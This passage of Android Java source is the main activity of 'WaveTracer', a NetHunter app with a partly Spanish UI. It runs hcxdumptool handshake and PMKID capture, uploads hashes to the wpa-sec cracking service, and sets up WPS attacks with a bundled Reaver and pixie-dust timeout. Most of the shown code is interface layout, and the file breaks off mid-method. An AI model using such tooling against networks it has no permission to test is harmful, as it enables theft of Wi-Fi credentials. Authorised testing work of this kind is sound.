package com.wavetracer.app;

import android.app.Activity;
import android.app.AlertDialog;
import android.content.ActivityNotFoundException;
import android.content.ComponentName;
import android.content.ContentValues;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageInfo;
import android.graphics.Canvas;
import android.graphics.Color;
import android.graphics.Paint;
import android.graphics.Path;
import android.graphics.RectF;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Environment;
import android.os.Handler;
import android.os.Looper;
import android.provider.MediaStore;
import android.view.Gravity;
import android.view.MotionEvent;
import android.view.View;
import android.view.inputmethod.InputMethodManager;
import android.widget.Button;
import android.widget.CheckBox;
import android.widget.EditText;
import android.widget.FrameLayout;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;

import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.FileReader;
import java.io.FileWriter;
import java.io.IOException;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.ConnectException;
import java.net.HttpURLConnection;
import java.net.UnknownHostException;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.Arrays;
import java.util.Collections;
import java.util.Comparator;
import java.util.HashSet;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.Set;
import java.util.concurrent.TimeUnit;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import java.util.zip.GZIPInputStream;

import javax.net.ssl.HostnameVerifier;
import javax.net.ssl.HttpsURLConnection;
import javax.net.ssl.SNIHostName;
import javax.net.ssl.SNIServerName;
import javax.net.ssl.SSLHandshakeException;
import javax.net.ssl.SSLParameters;
import javax.net.ssl.SSLSession;
import javax.net.ssl.SSLSocket;
import javax.net.ssl.SSLSocketFactory;

public class MainActivity extends Activity {
    private static final String ACTION_EXECUTE = "neoterm.action.remote.execute";
    private static final String EXTRA_COMMAND = "neoterm.extra.remote.execute.command";
    private static final String EXTRA_EXECUTABLE = "neoterm.extra.remote.execute.executable";
    private static final String EXTRA_SESSION_ID = "neoterm.extra.remote.execute.session";
    private static final String EXTRA_FOREGROUND = "neoterm.extra.remote.execute.foreground";
    private static final String NHTERM_PACKAGE = "com.offsec.nhterm";
    private static final String NHTERM_REMOTE_INTERFACE = "com.offsec.nhterm.ui.term.NeoTermRemoteInterface";
    private static final String KALI_WRAPPER = "/data/data/com.offsec.nhterm/files/usr/bin/kali";

    private static final String WAVETRACER_ROOT = "/wavetracer";
    private static final String CHROOT_ROOT = "/data/local/nhsystem/kalifs";
    private static final String TMP_DIR = WAVETRACER_ROOT + "/tmp";
    private static final String CAPTURE_DIR = WAVETRACER_ROOT + "/captures";
    private static final String STATE_DIR = WAVETRACER_ROOT + "/state";
    private static final String POTFILE = WAVETRACER_ROOT + "/hashes.potfile";
    private static final String SYNC_SCRIPT = WAVETRACER_ROOT + "/sync.sh";
    private static final String LIVE_CAPTURE_SCRIPT = WAVETRACER_ROOT + "/live_capture.py";
    private static final String WPS_SCAN_SCRIPT = WAVETRACER_ROOT + "/wps_scan.py";
    private static final String DOWNLOAD_SUBDIR = "WaveTracer";
    private static final String WPA_SEC_URL = "https://wpa-sec.stanev.org";
    private static final String WPA_SEC_HOST = "wpa-sec.stanev.org";
    private static final int WPA_SEC_PORT = 443;
    private static final String[] WPA_SEC_IP_FALLBACKS = new String[] {"104.21.44.73", "172.67.196.239"};

    private static final String PREFS = "wavetracer";
    private static final String DISCLAIMER_ACCEPTED = "disclaimer_accepted";
    private static final String WPA_SEC_KEY = "wpa_sec_key";
    private static final String CAPTURE_INTERFACE = "capture_interface";
    private static final String WPS_INTERFACE = "wps_interface";
    private static final String PIXIE_TIMEOUT = "pixie_timeout";

    private EditText interfaceInput;
    private EditText wpsInterfaceInput;
    private EditText pixieTimeoutInput;
    private EditText wpaSecKeyInput;
    private CheckBox gpsdCheck;
    private CheckBox passiveCheck;
    private CheckBox backgroundCaptureCheck;
    private CheckBox wpsOnlyCheck;
    private CheckBox wpsV1Check;
    private CheckBox wpsStrongFirstCheck;
    private StatusDotView captureStatusDot;
    private LinearLayout captureIdlePanel;
    private LinearLayout captureActivePanel;
    private LinearLayout liveCaptureResultsList;
    private TextView liveHandshakeCounterView;
    private TextView livePmkidCounterView;
    private TextView liveUniqueCounterView;
    private TextView liveCaptureStatusView;
    private TextView capturesStatusView;
    private TextView wpaSecStatusView;
    private TextView wpaSecPendingCounterView;
    private TextView wpaSecCrackedCounterView;
    private TextView wpaSecLocalCounterView;
    private TextView wpaSecRemoteCounterView;
    private TextView wpsStatusView;
    private TextView reaverVersionView;
    private LinearLayout captureResultsList;
    private LinearLayout wpaSecResultsList;
    private LinearLayout wpsResultsList;
    private Button configTabButton;
    private Button capturesTabButton;
    private Button wpaSecTabButton;
    private Button wpsTabButton;
    private Button settingsTabButton;
    private Button downloadAllButton;
    private View configTabView;
    private View capturesTabView;
    private View wpaSecTabView;
    private View wpsTabView;
    private View settingsTabView;
    private View disclaimerOverlay;
    private FrameLayout drawerOverlay;
    private LinearLayout drawerPanel;
    private int selectedTab = 0;
    private boolean liveCapturePolling = false;
    private float wpaSecPullStartY = -1f;
    private final Handler uiHandler = new Handler(Looper.getMainLooper());
    private Map<String, String> ouiVendors;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        enableImmersiveMode();
        setContentView(createRootView());
        applyDisclaimerVisibility();
        loadSyncedCaptures();
        scheduleLiveCaptureRefreshes();
    }

    @Override
    protected void onResume() {
        super.onResume();
        enableImmersiveMode();
        loadSyncedCaptures();
        scheduleCaptureRefreshes();
        scheduleLiveCaptureRefreshes();
    }

    @Override
    public void onWindowFocusChanged(boolean hasFocus) {
        super.onWindowFocusChanged(hasFocus);
        if (hasFocus) {
            enableImmersiveMode();
        }
    }

    private View createRootView() {
        FrameLayout shell = new FrameLayout(this);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackgroundColor(Color.rgb(246, 247, 249));

        LinearLayout header = new LinearLayout(this);
        header.setOrientation(LinearLayout.HORIZONTAL);
        header.setGravity(Gravity.CENTER_VERTICAL);
        header.setPadding(dp(10), dp(8), dp(10), dp(4));

        HamburgerButton menuButton = new HamburgerButton(this);
        menuButton.setContentDescription("Menu");
        menuButton.setBackground(roundedBackground(Color.WHITE, Color.rgb(216, 224, 234), 8));
        menuButton.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View view) {
                openDrawer();
            }
        });
        header.addView(menuButton, new LinearLayout.LayoutParams(dp(48), dp(48)));

        TextView appName = label("WaveTracer");
        appName.setTextSize(14);
        appName.setTypeface(Typeface.DEFAULT, Typeface.BOLD);
        LinearLayout.LayoutParams appNameParams = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        appNameParams.setMargins(dp(10), 0, 0, 0);
        header.addView(appName, appNameParams);
        root.addView(header, fullWidth(0));

        FrameLayout content = new FrameLayout(this);
        root.addView(content, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                0,
                1));

        configTabView = createConfigTab();
        capturesTabView = createCapturesTab();
        wpaSecTabView = createWpaSecTab();
        wpsTabView = createWpsTab();
        settingsTabView = createSettingsTab();
        content.addView(configTabView, matchParentFrame());
        content.addView(capturesTabView, matchParentFrame());
        content.addView(wpaSecTabView, matchParentFrame());
        content.addView(wpsTabView, matchParentFrame());
        content.addView(settingsTabView, matchParentFrame());

        shell.addView(root, matchParentFrame());

        drawerOverlay = createDrawerOverlay();
        shell.addView(drawerOverlay, matchParentFrame());

        selectTab(0);

        disclaimerOverlay = createDisclaimerOverlay();
        shell.addView(disclaimerOverlay, matchParentFrame());

        return shell;
    }

    private FrameLayout createDrawerOverlay() {
        FrameLayout overlay = new FrameLayout(this);
        overlay.setVisibility(View.GONE);
        overlay.setBackgroundColor(Color.argb(110, 18, 24, 34));
        overlay.setClickable(true);
        overlay.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View view) {
                closeDrawer();
            }
        });

        drawerPanel = new LinearLayout(this);
        drawerPanel.setOrientation(LinearLayout.VERTICAL);
        drawerPanel.setClickable(true);
        drawerPanel.setPadding(dp(18), dp(24), dp(18), dp(18));
        drawerPanel.setBackgroundColor(Color.WHITE);

        TextView title = title("WaveTracer");
        title.setTextSize(22);
        drawerPanel.addView(title, fullWidth(18));

        configTabButton = drawerButton("Capture");
        capturesTabButton = drawerButton("Capturas");
        wpaSecTabButton = drawerButton("WPA-sec");
        wpsTabButton = drawerButton("WPS");
        settingsTabButton = drawerButton("Ajustes");

        drawerPanel.addView(configTabButton, fullWidth(8));
        drawerPanel.addView(capturesTabButton, fullWidth(8));
        drawerPanel.addView(wpaSecTabButton, fullWidth(8));
        drawerPanel.addView(wpsTabButton, fullWidth(8));
        drawerPanel.addView(settingsTabButton, fullWidth(0));

        configTabButton.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View view) {
                selectTabFromDrawer(0);
            }
        });
        capturesTabButton.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View view) {
                selectTabFromDrawer(1);
            }
        });
        wpaSecTabButton.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View view) {
                selectTabFromDrawer(2);
            }
        });
        wpsTabButton.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View view) {
                selectTabFromDrawer(3);
            }
        });
        settingsTabButton.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View view) {
                selectTabFromDrawer(4);
            }
        });

        FrameLayout.LayoutParams panelParams = new FrameLayout.LayoutParams(
                dp(286),
                FrameLayout.LayoutParams.MATCH_PARENT);
        panelParams.gravity = Gravity.START;
        overlay.addView(drawerPanel, panelParams);
        return overlay;
    }

    private Button drawerButton(String text) {
        Button button = primaryButton(text);
        button.setGravity(Gravity.START | Gravity.CENTER_VERTICAL);
        button.setPadding(dp(14), 0, dp(14), 0);
        return button;
    }

    private void selectTabFromDrawer(int tab) {
        selectTab(tab);
        closeDrawer();
    }

    private void openDrawer() {
        if (drawerOverlay == null || drawerPanel == null) {
            return;
        }
        drawerOverlay.setVisibility(View.VISIBLE);
        drawerPanel.setTranslationX(-dp(286));
        drawerPanel.animate().translationX(0).setDuration(180).start();
    }

    private void closeDrawer() {
        if (drawerOverlay == null || drawerPanel == null || drawerOverlay.getVisibility() != View.VISIBLE) {
            return;
        }
        drawerPanel.animate()
                .translationX(-dp(286))
                .setDuration(160)
                .withEndAction(new Runnable() {
                    @Override
                    public void run() {
                        if (drawerOverlay != null) {
                            drawerOverlay.setVisibility(View.GONE);
                        }
                    }
                })
                .start();
    }

    private FrameLayout.LayoutParams matchParentFrame() {
        return new FrameLayout.LayoutParams(
                FrameLayout.LayoutParams.MATCH_PARENT,
                FrameLayout.LayoutParams.MATCH_PARENT);
    }

    private void selectTab(int selected) {
        selectedTab = selected;
        if (configTabView != null) {
            configTabView.setVisibility(selected == 0 ? View.VISIBLE : View.GONE);
        }
        if (capturesTabView != null) {
            capturesTabView.setVisibility(selected == 1 ? View.VISIBLE : View.GONE);
        }
        if (wpaSecTabView != null) {
            wpaSecTabView.setVisibility(selected == 2 ? View.VISIBLE : View.GONE);
        }
        if (wpsTabView != null) {
            wpsTabView.setVisibility(selected == 3 ? View.VISIBLE : View.GONE);
        }
        if (settingsTabView != null) {
            settingsTabView.setVisibility(selected == 4 ? View.VISIBLE : View.GONE);
        }
        styleDrawerButton(configTabButton, selected == 0);
        styleDrawerButton(capturesTabButton, selected == 1);
        styleDrawerButton(wpaSecTabButton, selected == 2);
        styleDrawerButton(wpsTabButton, selected == 3);
        styleDrawerButton(settingsTabButton, selected == 4);
        if (selected == 0) {
            scheduleLiveCaptureRefreshes();
        } else if (selected == 1) {
            loadSyncedCaptures();
            scheduleCaptureRefreshes();
        } else if (selected == 2) {
            refreshWpaSec(false);
        } else if (selected == 3) {
            loadWpsScanResults();
        }
    }

    private void styleDrawerButton(Button button, boolean selected) {
        if (button == null) {
            return;
        }
        button.setEnabled(true);
        button.setTypeface(Typeface.DEFAULT, selected ? Typeface.BOLD : Typeface.NORMAL);
        button.setTextColor(selected ? Color.rgb(20, 62, 122) : Color.rgb(31, 38, 52));
        button.setBackground(roundedBackground(
                selected ? Color.rgb(226, 237, 255) : Color.rgb(247, 248, 250),
                selected ? Color.rgb(137, 170, 218) : Color.rgb(218, 225, 234),
                8));
    }

    private View createConfigTab() {
        ScrollView scrollView = new ScrollView(this);
        scrollView.setFillViewport(true);

        LinearLayout root = verticalRoot();

        LinearLayout titleRow = new LinearLayout(this);
        titleRow.setOrientation(LinearLayout.HORIZONTAL);
        titleRow.setGravity(Gravity.CENTER_VERTICAL);
        TextView captureTitle = title("Capture");
        titleRow.addView(captureTitle, new LinearLayout.LayoutParams(
                0,
                LinearLayout.LayoutParams.WRAP_CONTENT,
                1));
        captureStatusDot = new StatusDotView(this);
        captureStatusDot.setContentDescription("Capture stopped");
        titleRow.addView(captureStatusDot, new LinearLayout.LayoutParams(dp(16), dp(16)));
        root.addView(titleRow, fullWidth(12));

        captureIdlePanel = new LinearLayout(this);
        captureIdlePanel.setOrientation(LinearLayout.VERTICAL);
        captureIdlePanel.addView(body("Captura de laboratorio con hcxdumptool dentro del chroot NetHunter."), fullWidth(14));

        gpsdCheck = checkbox("Use GPSD and save NMEA track", false);
        captureIdlePanel.addView(gpsdCheck, fullWidth(4));

        passiveCheck = checkbox("Passive only: no transmit / no deauth / no AP or client attacks", true);
        captureIdlePanel.addView(passiveCheck, fullWidth(4));

        backgroundCaptureCheck = checkbox("Lanzar en segundo plano", false);
        captureIdlePanel.addView(backgroundCaptureCheck, fullWidth(12));

        Button runButton = primaryButton("RUN");
        runButton.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View view) {
                runCapture();
            }
        });
        captureIdlePanel.addView(runButton, fullWidth(12));
        root.addView(captureIdlePanel, fullWidth(0));

        captureActivePanel = new LinearLayout(this);
        captureActivePanel.setOrientation(LinearLayout.VERTICAL);
        captureActivePanel.setVisibility(View.GONE);

        Button stopButton = primaryButton("STOP");
        stopButton.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View view) {
                stopCapture();
            }
        });
        captureActivePanel.addView(stopButton, fullWidth(12));

        liveHandshakeCounterView = body("Handshakes capturados: 0");
        livePmkidCounterView = body("Numero de pmkids capturados: 0");
        liveUniqueCounterView = body("Hashes unicos: 0");
        liveCaptureStatusView = body("Esperando datos de hcxdumptool...");
        captureActivePanel.addView(liveHandshakeCounterView, fullWidth(4));
        captureActivePanel.addView(livePmkidCounterView, fullWidth(4));
        captureActivePanel.addView(liveUniqueCounterView, fullWidth(10));
        captureActivePanel.addView(liveCaptureStatusView, fullWidth(12));

        captureActivePanel.addView(label("Redes en tiempo real"), fullWidth(6));
        liveCaptureResultsList = new LinearLayout(this);
        liveCaptureResultsList.setOrientation(LinearLayout.VERTICAL);
        captureActivePanel.addView(liveCaptureResultsList, fullWidth(0));
        root.addView(captureActivePanel, fullWidth(0));

        scrollView.addView(root);
        return scrollView;
    }

    private View createCapturesTab() {
        ScrollView scrollView = new ScrollView(this);
        scrollView.setFillViewport(true);

        LinearLayout root = verticalRoot();

        root.addView(title("Capturas"), fullWidth(12));
        root.addView(body("Estado del chroot: " + POTFILE), fullWidth(12));

        LinearLayout actions = new LinearLayout(this);
        actions.setOrientation(LinearLayout.HORIZONTAL);

        Button syncButton = primaryButton("Sync hashes");
        syncButton.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View view) {
                syncHashes();
            }
        });
        actions.addView(syncButton, weight(1, 6));

        downloadAllButton = primaryButton("Descargar todas");
        downloadAllButton.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View view) {
                downloadAllExports();
            }
        });
        actions.addView(downloadAllButton, weight(1, 0));
        root.addView(actions, fullWidth(10));

        capturesStatusView = body("Los hashes sincronizados apareceran aqui.");
        root.addView(capturesStatusView, fullWidth(12));

        root.addView(label("Redes capturadas"), fullWidth(6));
        captureResultsList = new LinearLayout(this);
        captureResultsList.setOrientation(LinearLayout.VERTICAL);
        showCaptureMessage("No hay resultados cargados.");
        root.addView(captureResultsList, fullWidth(0));

        scrollView.addView(root);
        return scrollView;
    }

    private View createWpaSecTab() {
        ScrollView scrollView = new ScrollView(this);
        scrollView.setFillViewport(true);
        scrollView.setOnTouchListener(new View.OnTouchListener() {
            @Override
            public boolean onTouch(View view, MotionEvent event) {
                ScrollView scroll = (ScrollView) view;
                if (event.getAction() == MotionEvent.ACTION_DOWN && scroll.getScrollY() == 0) {
                    wpaSecPullStartY = event.getY();
                } else if (event.getAction() == MotionEvent.ACTION_UP) {
                    if (wpaSecPullStartY >= 0 && event.getY() - wpaSecPullStartY > dp(80) && scroll.getScrollY() == 0) {
                        refreshWpaSec(true);
                    }
                    wpaSecPullStartY = -1f;
                } else if (event.getAction() == MotionEvent.ACTION_CANCEL) {
                    wpaSecPullStartY = -1f;
                }
                return false;
            }
        });

        LinearLayout root = verticalRoot();

        root.addView(title("WPA-sec"), fullWidth(12));

        LinearLayout statusCounters = new LinearLayout(this);
        statusCounters.setOrientation(LinearLayout.HORIZONTAL);
        wpaSecPendingCounterView = counterBox("Pendiente", "0");
        wpaSecCrackedCounterView = counterBox("Crackeadas", "0");
        statusCounters.addView(wpaSecPendingCounterView, weight(1, 6));
        statusCounters.addView(wpaSecCrackedCounterView, weight(1, 0));
        root.addView(statusCounters, fullWidth(8));

        LinearLayout counters = new LinearLayout(this);
        counters.setOrientation(LinearLayout.HORIZONTAL);
        wpaSecLocalCounterView = counterBox("Local", "0");
        wpaSecRemoteCounterView = counterBox("Subidas", "0");
        counters.addView(wpaSecLocalCounterView, weight(1, 6));
        counters.addView(wpaSecRemoteCounterView, weight(1, 0));
        root.addView(counters, fullWidth(10));

        Button syncButton = primaryButton("Sync");
        syncButton.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View view) {
                syncWpaSec();
            }
        });
        root.addView(syncButton, fullWidth(10));

        wpaSecStatusView = body("Desliza hacia abajo para refrescar.");
        root.addView(wpaSecStatusView, fullWidth(12));

        root.addView(label("Redes subidas"), fullWidth(6));
        wpaSecResultsList = new LinearLayout(this);
        wpaSecResultsList.setOrientation(LinearLayout.VERTICAL);
        showWpaSecMessage("Configura tu key en Ajustes.");
        root.addView(wpaSecResultsList, fullWidth(0));

        scrollView.addView(root);
        return scrollView;
    }

    private View createWpsTab() {
        ScrollView scrollView = new ScrollView(this);
        scrollView.setFillViewport(true);

        LinearLayout root = verticalRoot();
        root.addView(title("WPS"), fullWidth(12));

        LinearLayout actions = new LinearLayout(this);
        actions.setOrientation(LinearLayout.HORIZONTAL);
        Button scanButton = primaryButton("Escanear");
        scanButton.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View view) {
                scanWpsNetworks();
            }
        });
        actions.addView(scanButton, weight(1, 6));

        Button refreshButton = primaryButton("Refrescar");
        refreshButton.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View view) {
                loadWpsScanResults();
            }
        });
        actions.addView(refreshButton, weight(1, 0));
        root.addView(actions, fullWidth(10));

        LinearLayout filters = new LinearLayout(this);
        filters.setOrientation(LinearLayout.VERTICAL);
        filters.setPadding(dp(10), dp(8), dp(10), dp(8));
        filters.setBackground(roundedBackground(Color.WHITE, Color.rgb(216, 224, 234), 8));
        filters.addView(label("Filtros"), fullWidth(2));
        wpsStrongFirstCheck = checkbox("Ordenar por potencia", true);
        wpsOnlyCheck = checkbox("Solo redes con WPS", true);
        wpsV1Check = checkbox("Solo WPS 1.x", false);
        View.OnClickListener filterRefresh = new View.OnClickListener() {
            @Override
            public void onClick(View view) {
                loadWpsScanResults();
            }
        };
        wpsStrongFirstCheck.setOnClickListener(filterRefresh);
        wpsOnlyCheck.setOnClickListener(filterRefresh);
        wpsV1Check.setOnClickListener(filterRefresh);
        filters.addView(wpsStrongFirstCheck, fullWidth(0));
        filters.addView(wpsOnlyCheck, fullWidth(0));
        filters.addView(wpsV1Check, fullWidth(0));
        root.addView(filters, fullWidth(10));

        wpsStatusView = body("Pulsa Escanear para crear el inventario WPS con iw local.");
        root.addView(wpsStatusView, fullWidth(12));

        wpsResultsList = new LinearLayout(this);
        wpsResultsList.setOrientation(LinearLayout.VERTICAL);
        showWpsMessage("Sin escaneo cargado.");
        root.addView(wpsResultsList, fullWidth(0));

        scrollView.addView(root);
        return scrollView;
    }

    private View createSettingsTab() {
        ScrollView scrollView = new ScrollView(this);
        scrollView.setFillViewport(true);

        LinearLayout root = verticalRoot();

        root.addView(title("Ajustes"), fullWidth(12));
        root.addView(body("Version de la app: " + getVersionName()), fullWidth(16));

        interfaceInput = input("Interfaz para captura masiva (monitor)", getSavedCaptureInterface());
        interfaceInput.setSingleLine(true);
        root.addView(labeled("Interfaz para captura masiva (monitor)", interfaceInput), fullWidth(10));

        wpsInterfaceInput = input("Interfaz para ataques WPS", getSavedWpsInterface());
        wpsInterfaceInput.setSingleLine(true);
        root.addView(labeled("Interfaz para ataques WPS", wpsInterfaceInput), fullWidth(10));

        pixieTimeoutInput = input("Timeout para pixie dust (segundos)", getSavedPixieTimeout());
        pixieTimeoutInput.setSingleLine(true);
        root.addView(labeled("Timeout para pixie dust (segundos)", pixieTimeoutInput), fullWidth(10));

        Button saveSettingsButton = primaryButton("Guardar ajustes");
        saveSettingsButton.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View view) {
                saveRuntimeSettings(true);
            }
        });
        root.addView(saveSettingsButton, fullWidth(16));

        root.addView(label("Reaver"), fullWidth(6));
        reaverVersionView = body("Binario integrado: pendiente de comprobar.");
        root.addView(reaverVersionView, fullWidth(8));

        Button checkReaverButton = primaryButton("Comprobar Reaver");
        checkReaverButton.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View view) {
                checkReaverVersion();
            }
        });
        root.addView(checkReaverButton, fullWidth(16));

        wpaSecKeyInput = input("WPA-sec key", getSavedWpaSecKey());
        wpaSecKeyInput.setSingleLine(true);
        root.addView(labeled("WPA-sec key", wpaSecKeyInput), fullWidth(10));

        Button saveKeyButton = primaryButton("Guardar key");
        saveKeyButton.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View view) {
                saveWpaSecKey();
            }
        });
        root.addView(saveKeyButton, fullWidth(16));

        Button dependenciesButton = primaryButton("Descargar e instalar dependencias");
        dependenciesButton.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View view) {
                installDependencies();
            }
        });
        root.addView(dependenciesButton, fullWidth(12));

        scrollView.addView(root);
        return scrollView;
    }

    private void runCapture() {
        hideKeyboard();
        saveRuntimeSettings(false);
        String command = buildCaptureCommand(true);
        if (command == null) {
            return;
        }

        boolean runInBackground = backgroundCaptureCheck != null && backgroundCaptureCheck.isChecked();
        launchInChroot(command, !runInBackground);
        scheduleLiveCaptureRefreshes();
    }

    private void stopCapture() {
        String command = buildStopCaptureCommand(true);
        if (command == null) {
            return;
        }
        launchInChroot(command, true);
        scheduleLiveCaptureRefreshes();
    }

    private void syncHashes() {
        String command = buildSyncCommand(true);
        if (command == null) {
            return;
        }
        launchInChroot(command, true);
        if (capturesStatusView != null) {
            capturesStatusView.setText("Sync hashes abierto en NetHunter Terminal.");
        }
        scheduleCaptureRefreshes();
    }

    private void installDependencies() {
        String command = buildInstallDependenciesCommand(true);
        if (command != null) {
            launchInChroot(command, true);
        }
    }

    private void checkReaverVersion() {
        final File reaver = ensureBundledTool("reaver");
        if (reaver == null) {
            if (reaverVersionView != null) {
                reaverVersionView.setText("Binario integrado: no se pudo extraer.");
            }
            Toast.makeText(this, "No se pudo extraer Reaver integrado.", Toast.LENGTH_LONG).show();
            return;
        }
        if (reaverVersionView != null) {
            reaverVersionView.setText("Comprobando " + reaver.getAbsolutePath());
        }
        new Thread(new Runnable() {
            @Override
            public void run() {
                final CommandResult result = runRootCommandCapture(androidToolEnvPrefix() + shellQuote(reaver.getAbsolutePath()) + " --help 2>&1 | head -n 8", 10);
                runOnUiThread(new Runnable() {
                    @Override
                    public void run() {
                        String firstLine = firstNonEmptyLine(result.output);
                        if (firstLine.length() == 0) {
                            firstLine = result.exitCode == 0 ? "Reaver integrado listo." : "Reaver integrado fallo: " + result.exitCode;
                        }
                        if (reaverVersionView != null) {
                            reaverVersionView.setText("Binario integrado: " + firstLine);
                        }
                        new AlertDialog.Builder(MainActivity.this)
                                .setTitle("Reaver integrado")
                                .setMessage(result.output.length() == 0 ? firstLine : result.output)
                                .setPositiveButton("Cerrar", null)
                                .show();
                    }
                });
            }
        }).start();
    }

    private void scanWpsNetworks() {
        hideKeyboard();
        saveRuntimeSettings(false);
        final String iface = value(wpsInterfaceInput, getSavedWpsInterface()).trim();
        if (!isSafeInterfaceName(iface)) {
            Toast.makeText(this, "Interfaz WPS invalida.", Toast.LENGTH_LONG).show();
            return;
        }
        if (wpsStatusView != null) {
            wpsStatusView.setText("Escaneando con iw dev " + iface + " scan...");
        }
        if (wpsResultsList != null) {
            showWpsMessage("Escaneo local en curso...");
        }
        new Thread(new Runnable() {
            @Override
            public void run() {
                final CommandResult result = runRootCommandCapture("/system/bin/iw dev " + iface + " scan 2>&1", 70);
                final List<WpsNetworkRecord> records = result.exitCode == 0 ? parseIwScanOutput(result.output) : new ArrayList<WpsNetworkRecord>();
                if (records.size() > 0) {
                    writeWpsScanRecords(records);
                }
                runOnUiThread(new Runnable() {
                    @Override
                    public void run() {
                        if (result.exitCode != 0 && records.size() == 0) {
                            if (wpsStatusView != null) {
                                wpsStatusView.setText("iw scan fallo: " + firstNonEmptyLine(result.output));
                            }
                            showWpsMessage(result.output.length() == 0 ? "iw scan fallo." : result.output);
                            return;
                        }
                        renderWpsScanRecords(records);
                    }
                });
            }
        }).start();
    }

    private void scheduleWpsRefreshes() {
        Handler handler = new Handler(Looper.getMainLooper());
        handler.postDelayed(new Runnable() {
            @Override
            public void run() {
                loadWpsScanResults();
            }
        }, 2500);
        handler.postDelayed(new Runnable() {
            @Override
            public void run() {
                loadWpsScanResults();
            }
        }, 7000);
        handler.postDelayed(new Runnable() {
            @Override
            public void run() {
                loadWpsScanResults();
            }
        }, 15000);
    }

    private void saveWpaSecKey() {
        String key = value(wpaSecKeyInput, "").trim().toLowerCase(Locale.US);
        if (key.length() == 0) {
            getSharedPreferences(PREFS, MODE_PRIVATE).edit().remove(WPA_SEC_KEY).apply();
            Toast.makeText(this, "WPA-sec key borrada.", Toast.LENGTH_SHORT).show();
            return;
        }
        if (!isValidWpaSecKey(key)) {
            Toast.makeText(this, "La key debe tener 32 caracteres hexadecimales.", Toast.LENGTH_LONG).show();
            return;
        }
        getSharedPreferences(PREFS, MODE_PRIVATE).edit().putString(WPA_SEC_KEY, key).apply();
        Toast.makeText(this, "WPA-sec key guardada.", Toast.LENGTH_SHORT).show();
    }

    private String getSavedWpaSecKey() {
        return getSharedPreferences(PREFS, MODE_PRIVATE).getString(WPA_SEC_KEY, "");
    }

    private String getSavedCaptureInterface() {
        return getSharedPreferences(PREFS, MODE_PRIVATE).getString(CAPTURE_INTERFACE, "wlan2");
    }

    private String getSavedWpsInterface() {
        return getSharedPreferences(PREFS, MODE_PRIVATE).getString(WPS_INTERFACE, "wlan0");
    }

    private String getSavedPixieTimeout() {
        return getSharedPreferences(PREFS, MODE_PRIVATE).getString(PIXIE_TIMEOUT, "60");
    }

    private void saveRuntimeSettings(boolean toast) {
        String captureIface = value(interfaceInput, getSavedCaptureInterface()).trim();
        String wpsIface = value(wpsInterfaceInput, getSavedWpsInterface()).trim();
        String timeout = value(pixieTimeoutInput, getSavedPixieTimeout()).trim();
        if (captureIface.length() == 0) {
            captureIface = "wlan2";
        }
        if (wpsIface.length() == 0) {
            wpsIface = "wlan0";
        }
        if (!timeout.matches("[0-9]{1,4}")) {
            timeout = "60";
        }
        getSharedPreferences(PREFS, MODE_PRIVATE)
                .edit()
                .putString(CAPTURE_INTERFACE, captureIface)
                .putString(WPS_INTERFACE, wpsIface)
                .putString(PIXIE_TIMEOUT, timeout)
                .apply();
        if (toast) {
            Toast.makeText(this, "Ajustes guardados.", Toast.LENGTH_SHORT).show();
        }
    }

    private String getCurrentWpaSecKey() {
        String key = value(wpaSecKeyInput, getSavedWpaSecKey()).trim().toLowerCase(Locale.US);
        if (isValidWpaSecKey(key)) {
            getSharedPreferences(PREFS, MODE_PRIVATE).edit().putString(WPA_SEC_KEY, key).apply();
        }
        return key;
    }

    private boolean isValidWpaSecKey(String key) {
        return key != null && key.matches("(?i)[0-9a-f]{32}");
    }

    private void refreshWpaSec(boolean fromPull) {
        final String key = getCurrentWpaSecKey();
        final CaptureSummary local = readLocalCaptureSummary();
        updateWpaSecCounters(local.records.size(), -1);
        if (!isValidWpaSecKey(key)) {
            if (wpaSecStatusView != null) {
                wpaSecStatusView.setText("Configura tu key de WPA-sec en Ajustes.");
            }
            showWpaSecMessage("No hay key de WPA-sec guardada.");
            return;
        }
        if (wpaSecStatusView != null) {
            wpaSecStatusView.setText(fromPull ? "Refrescando..." : "Consultando WPA-sec...");
        }
        new Thread(new Runnable() {
            @Override
            public void run() {
                final WpaSecState state = new WpaSecState();
                state.localCount = local.records.size();
                try {
                    state.records.putAll(fetchWpaSecNetworks(key));
                    mergeFoundsIntoRecords(fetchWpaSecFounds(key), state.records);
                    state.statusLine = "WPA-sec actualizado.";
